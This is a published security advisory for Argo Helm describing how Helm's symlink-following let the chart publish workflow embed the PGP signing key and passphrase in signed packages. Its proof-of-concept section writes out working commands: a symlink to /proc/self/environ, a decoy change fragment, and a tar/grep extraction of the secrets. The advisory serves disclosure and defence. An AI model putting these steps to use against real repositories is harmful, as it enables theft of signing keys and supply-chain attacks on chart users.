---
title: "Argo Helm – Symlinked chart file leaks PGP signing key and passphrase"
date: 2026-12-18
draft: false
weight: 2
project: "Argo Helm"
ghsa: "GHSA-jh6c-5r67-5fvr"
cve: ""
severity: "High"
vector: "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:A/VC:H/VI:N/VA:N/SC:N/SI:H/SA:N"
cvss_version: "4.0"
disclosed: "2026-12-18"
status: "Published"
affected: "argo-helm >= 5.32.2"
patched: "Fixed in commit 2d73eed6"
cwe: ["CWE-59", "CWE-200", "CWE-522"]
description: "Helm v4.2.3 follows symlinks inside chart trees. A symlink to /proc/self/environ caused the signing key and passphrase to be embedded in the published, signed chart package."
tags: ["Argo Helm", "Supply Chain", "Secrets", "Helm"]
---

## Summary

The chart publish workflow exposes `PGP_PRIVATE_KEY` and `PGP_PASSPHRASE` to the Helm packaging process and runs `helm package --sign` on PR-controlled chart directories. Helm v4.2.3 follows symlinks inside chart trees and embeds the resolved target's contents as a regular file in the packaged `.tgz`.

A merged PR can add a symlink inside a chart pointing to `/proc/self/environ`, along with a normal, valid change fragment. Existing PR checks pass. After the merge, the automatic publish workflow packages and signs the chart. Helm resolves the symlink inside its own process and embeds the process environment, including `PGP_PRIVATE_KEY` and `PGP_PASSPHRASE`, in the signed chart package.

The package is subsequently published through GitHub Releases, the gh-pages Helm index, and GHCR. An attacker can download the package and recover the long-lived chart-signing private key and passphrase, allowing arbitrary malicious charts to be signed as Argo Helm maintainers. This is a High severity supply-chain integrity vulnerability.

## Technical details

**Repository:** `argoproj/argo-helm`
**Commit:** `498eab0e3e37afba6736095c22b7a54ba5d1609a`
**Affected component:** release automation (`.github/workflows/publish.yml`), all charts

In `.github/workflows/publish.yml`, the Package and sign charts step exposes the signing secrets to the Helm process:

```yaml
- name: Package and sign charts
  if: steps.list-changed.outputs.changed == 'true'
  env:
    CHARTS: ${{ steps.list-changed.outputs.charts }}
    PGP_PRIVATE_KEY: "${{ secrets.PGP_PRIVATE_KEY }}"
    PGP_PASSPHRASE: "${{ secrets.PGP_PASSPHRASE }}"
  run: |
    for chart in "${charts[@]}"; do
      helm package "${chart}" \
        --destination .cr-release-packages \
        "${sign_args[@]}"
    done
```

The package job pins Helm v4.2.3. This version follows symlinks and includes the resolved target when packaging:

```text
level=INFO msg="found symbolic link in path. Contents of linked file included and used" path=.../leakenv resolved=/proc/<pid>/environ
```

The resulting `.tgz` contains `leakenv` as a regular file with the raw bytes from `/proc/self/environ`.

### Why PR checks don't catch it

- `.github/workflows/lint-and-test.yml` runs `helm dependency build`, `ct lint`, `helm-docs`, and `ct install`. None reject chart-tree symlinks.
- `helm lint --strict` exits successfully on a chart containing the symlink and only emits the warning above.
- `helm dependency build` also exits successfully.
- `scripts/verify-chart-dependencies.sh` only inspects `.tgz` files under `charts/<chart>/charts/` — not chart-root files or symlinks.
- The default `.helmignore` files do not exclude the symlink path.
- A valid change fragment keeps `scripts/lint-changelog.sh` green.

After merge, the publish workflow automatically builds and signs the changed chart. The release job publishes the signed `.tgz` through `cr upload`, `cr index --push`, and `helm push`.

## Proof of concept

Local verification with the workflow's pinned Helm v4.2.3:

```bash
helm version --short
# v4.2.3+g43e8b7f

ln -s /proc/self/environ /tmp/chart/leakenv

FOO_TEST_SECRET=SECRET123 helm lint --strict /tmp/chart
# Exit code: 0
# Logs: found symbolic link in path. Contents of linked file included and used

FOO_TEST_SECRET=SECRET123 helm package /tmp/chart -d /tmp/out
# Exit code: 0

tar -tzf /tmp/out/chart-1.2.3.tgz | grep leakenv
# chart/leakenv

tar -xOzf /tmp/out/chart-1.2.3.tgz chart/leakenv | tr '\0' '\n' | grep '^FOO_TEST_SECRET='
# FOO_TEST_SECRET=SECRET123
```

End-to-end attack scenario:

```bash
ln -s /proc/self/environ charts/argo-cd/leakenv

cat > charts/argo-cd/changes/leak.yaml <<'EOF'
bump: patch
kind: fixed
description: minor chart fix
EOF
```

Existing PR CI passes. After merge the publish workflow packages and signs with `PGP_PRIVATE_KEY` and `PGP_PASSPHRASE` in the process environment. Download the published package and extract the environment:

```bash
tar -xOzf argo-cd-<version>.tgz argo-cd/leakenv \
  | tr '\0' '\n' \
  | grep -E '^PGP_(PRIVATE_KEY|PASSPHRASE)='
```

A symlink to `$RUNNER_TEMP/signing/passphrase.txt` leaks the passphrase the same way, so removing the secrets from the environment alone won't stop it — the fix has to reject symlinks in the chart.

## Impact

The long-lived chart-signing private key and its passphrase are disclosed to anyone who downloads the published chart package.

An attacker can subsequently sign arbitrary malicious chart packages using the compromised Argo Helm signing identity. This defeats the `helm --verify` provenance trust model and enables supply-chain attacks against chart consumers who trust the Argo Helm signing key.

The packaging process environment may also expose other environment variables, but the signing key and passphrase alone are sufficient to compromise the maintainer signing identity.

## Patches

Fixed in commit `2d73eed6`, which rejects symbolic links in charts during PR checks and before packaging.

No chart release is required. No commit in the repository's history has added a symbolic link under `charts/`, so no previously published package exposed the signing key through this vulnerability.

## References

- [GHSA-jh6c-5r67-5fvr](https://github.com/advisories/GHSA-jh6c-5r67-5fvr)
- Commit `498eab0e...` (reported), `2d73eed6` (fixed)
